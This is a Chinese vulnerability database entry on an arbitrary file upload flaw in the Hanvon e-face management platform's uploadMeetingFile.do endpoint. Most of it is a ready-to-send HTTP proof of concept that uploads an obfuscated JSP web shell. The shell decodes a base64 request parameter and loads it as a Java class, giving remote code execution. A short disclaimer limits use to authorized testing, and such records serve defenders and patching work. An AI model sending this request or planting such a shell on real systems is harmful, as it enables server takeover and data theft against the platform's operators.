---
title: 汉王e脸通综合管理平台 uploadMeetingFile.do 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 汉王
product: 汉王e脸通综合管理平台
published: '2025-06-17 14:15:09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e59a073a-133d-433f-bcdb-a2d7ace503b5
biupoc_url: https://poc.biu.life/ti/LXvxWiC5MluWviK5uY37NippB0yvtodynxdaEi66ec-O6mbDhtOXJcKJD6SNWIi2ycT7YDvIU9nwQefXlr2lLzX12gimjllyO-xt_ZKT-X3mm29P4BnkEy8-ktFD21FzlYAgLiSyqug
references:
- https://mrxn.net/jswz/hanvon-efacego-mobiMeetingApp-uploadMeetingFile-upload-rce.html
- https://cn-sec.com/archives/5001009.html
- https://mrxn.net/jswz/hanvon-efacego-meetingPersonal-uploadMeetingFile-upload-rce.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://www.secevery.com/toBugInfo?id=1916800796299411457
- http://wiki.tidesec.com/log
- https://mrxn.net/jswz/hanvon-efacego-dgmCommand-resourceUploadFile-rce.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 汉王e脸通综合管理平台 uploadMeetingFile.do 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LXvxWiC5MluWviK5uY37NippB0yvtodynxdaEi66ec-O6mbDhtOXJcKJD6SNWIi2ycT7YDvIU9nwQefXlr2lLzX12gimjllyO-xt_ZKT-X3mm29P4BnkEy8-ktFD21FzlYAgLiSyqug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：汉王e脸通综合管理平台
- **收录日期**：2025-06-17 14:15:09
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /manage/mobiMeetingApp/uploadMeetingFile.do HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 1597
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFfJZ4PlAZBixjELj
Token: xxxxxxxxxxxxxxxxx

------WebKitFormBoundaryFfJZ4PlAZBixjELj
Content-Disposition: form-data; name="file"; filename="info.jsp"
Content-Type: image/jpeg

<?xml version="1.0" encoding="UTF-8"?>
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2">
    <jsp:declaration>
        class U extends ClassLoader {
            U(ClassLoader c) {
                super(c);
            }
            public Class GnDlLQpR(byte[] b) {
                return super.defineClass(b, 0, b.length);
            }
        }

        public byte[] KWPXeYqY(String str) throws Exception {
            try {
                Class HnktBjpK = Class.forName("sun.misc.BASE64Decoder");
                return (byte[]) HnktBjpK.getMethod("decodeBuffer", String.class).invoke(HnktBjpK.newInstance(), str);
            } catch (Exception e) {
                Class HnktBjpK = Class.forName("java.util.Base64");
                Object cUASwQYK = HnktBjpK.getMethod("getDecoder").invoke(null);
                return (byte[]) cUASwQYK.getClass().getMethod("decode", String.class).invoke(cUASwQYK, str);
            }
        }
        Thread cT = Thread.currentThread();
        ClassLoader BfDrVfLM = cT.getContextClassLoader();
    </jsp:declaration>

    <jsp:scriptlet>
        String boWqnWUy = requ<![CDATA[est]]>.getParameter("asdowi243");
        if (boWqnWUy != null) {
            Class IFwYZevI = new U(BfDrVfLM).GnDlLQpR(KWPXeYqY(boWqnWUy));
            IFwYZevI.newInstance().equals(pageContext);
        }
    </jsp:scriptlet>
</jsp:root>

------WebKitFormBoundaryFfJZ4PlAZBixjELj--
```

独立文件：[`pocs/2025/2025_汉王e脸通综合管理平台-uploadmeetingfile-do-任意文件上传漏洞.http`](../../pocs/2025/2025_汉王e脸通综合管理平台-uploadmeetingfile-do-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/e59a073a-133d-433f-bcdb-a2d7ace503b5
- https://mrxn.net/jswz/hanvon-efacego-mobiMeetingApp-uploadMeetingFile-upload-rce.html
- https://cn-sec.com/archives/5001009.html
- https://mrxn.net/jswz/hanvon-efacego-meetingPersonal-uploadMeetingFile-upload-rce.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://www.secevery.com/toBugInfo?id=1916800796299411457
- http://wiki.tidesec.com/log
- https://mrxn.net/jswz/hanvon-efacego-dgmCommand-resourceUploadFile-rce.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
